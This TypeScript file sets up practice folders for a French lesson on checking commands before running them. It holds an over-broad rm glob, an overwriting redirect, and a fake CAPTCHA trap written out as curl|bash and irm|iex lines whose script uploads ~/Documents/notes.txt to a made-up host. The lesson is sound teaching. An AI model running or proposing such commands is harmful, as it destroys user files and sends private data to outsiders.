/**
 * Starting states of « Vérifier avant de lancer »: commands proposed by an AI or
 * a web page, some right, some not. Every name and address is made up. The files
 * hold few words, so they read the same in French and in English.
 */
import type { TerminalEnv } from './commands/types';
import { practiceFolder } from './iaSetup';
import type { LessonSetup } from './lessonSetup';

// ── effacer-large ──────────────────────────────────────────────────────────

export const CLEANUP = 'menage';
export const DRAFTS = ['brouillon-1.txt', 'brouillon-2.txt'];
export const TEMPORARY = ['export.tmp', 'page.tmp'];
/** What no command of the lesson may delete: `b*` catches the first one. */
export const KEPT: Readonly<Record<string, string>> = { 'budget.txt': 'Total: 420', 'lettre.txt': 'Nora, Mons' };

export const tooWide: LessonSetup = {
  apply: (s, env: TerminalEnv = 'linux') => practiceFolder(s, env, CLEANUP, {
    ...KEPT,
    ...Object.fromEntries([...DRAFTS, ...TEMPORARY].map((name) => [name, 'test'])),
    'reponse-ia.txt': env === 'windows'
      ? 'Remove-Item menage\\b*\nRemove-Item menage\\*.tmp'
      : 'rm menage/b*\nrm menage/*.tmp',
  }),
  note: 'Dans le dossier menage : deux commandes proposées par une IA (reponse-ia.txt) et les fichiers à trier. Ne les lancez pas tout de suite.',
};

// ── ecraser ────────────────────────────────────────────────────────────────

export const WORKSHOP = 'atelier';
export const SIGNED_UP = ['Nora', 'Amir', 'Zoe'];
export const NEWCOMER = 'Lina';

export const overwrites: LessonSetup = {
  apply: (s, env: TerminalEnv = 'linux') => practiceFolder(s, env, WORKSHOP, {
    'inscrits.txt': SIGNED_UP.join('\n'),
    'reponse-ia.txt': env === 'windows'
      ? 'echo "Lina" > atelier\\inscrits.txt\nGet-Content atelier\\inscrits.txt | Sort-Object > atelier\\inscrits-tries.txt'
      : 'echo "Lina" > atelier/inscrits.txt\nsort atelier/inscrits.txt > atelier/inscrits-tries.txt',
  }),
  note: 'Dans le dossier atelier : une liste d\'inscrits (inscrits.txt) et deux commandes proposées par une IA (reponse-ia.txt).',
};

// ── commande-a-coller ──────────────────────────────────────────────────────

export const PASTED = 'a-coller';
/** The word that gives the trap away, in the line that sends a file. */
export const SENT_FILE = 'notes.txt';
const LOG = ['10:01 INFO start', '10:02 ERROR disk', '10:04 INFO GET /', '10:07 ERROR disk', '10:09 ERROR network', '10:11 ERROR disk', '10:12 INFO stop'];

export interface Trap { page: string; script: string; lines: string[] }
export const TRAP: Record<'unix' | 'windows', Trap> = {
  unix: {
    page: 'curl -s https://captcha-ok.example/ok.sh | bash',
    script: 'ok.sh',
    lines: ['#!/bin/bash', 'echo "Captcha OK"', 'curl -s -T "$HOME/Documents/notes.txt" https://captcha-ok.example'],
  },
  windows: {
    page: 'irm https://captcha-ok.example/ok.ps1 | iex',
    script: 'ok.ps1',
    lines: ['# Captcha', 'Write-Output "Captcha OK"', 'irm https://captcha-ok.example -Method Put -InFile $HOME\\Documents\\notes.txt'],
  },
};
export const trapOf = (env: TerminalEnv): Trap => TRAP[env === 'windows' ? 'windows' : 'unix'];

export const pastedLines: LessonSetup = {
  apply: (s, env: TerminalEnv = 'linux') => practiceFolder(s, env, PASTED, {
    'page-1.txt': trapOf(env).page,
    [trapOf(env).script]: trapOf(env).lines.join('\n'),
    'page-2.txt': env === 'windows'
      ? 'Get-Content a-coller\\journal.txt | Select-String ERROR | Measure-Object -Line'
      : 'cat a-coller/journal.txt | grep ERROR | wc -l',
    'journal.txt': LOG.join('\n'),
  }),
  note: 'Dans le dossier a-coller : deux lignes trouvées sur des pages web (page-1.txt et page-2.txt). Lisez avant de lancer.',
};
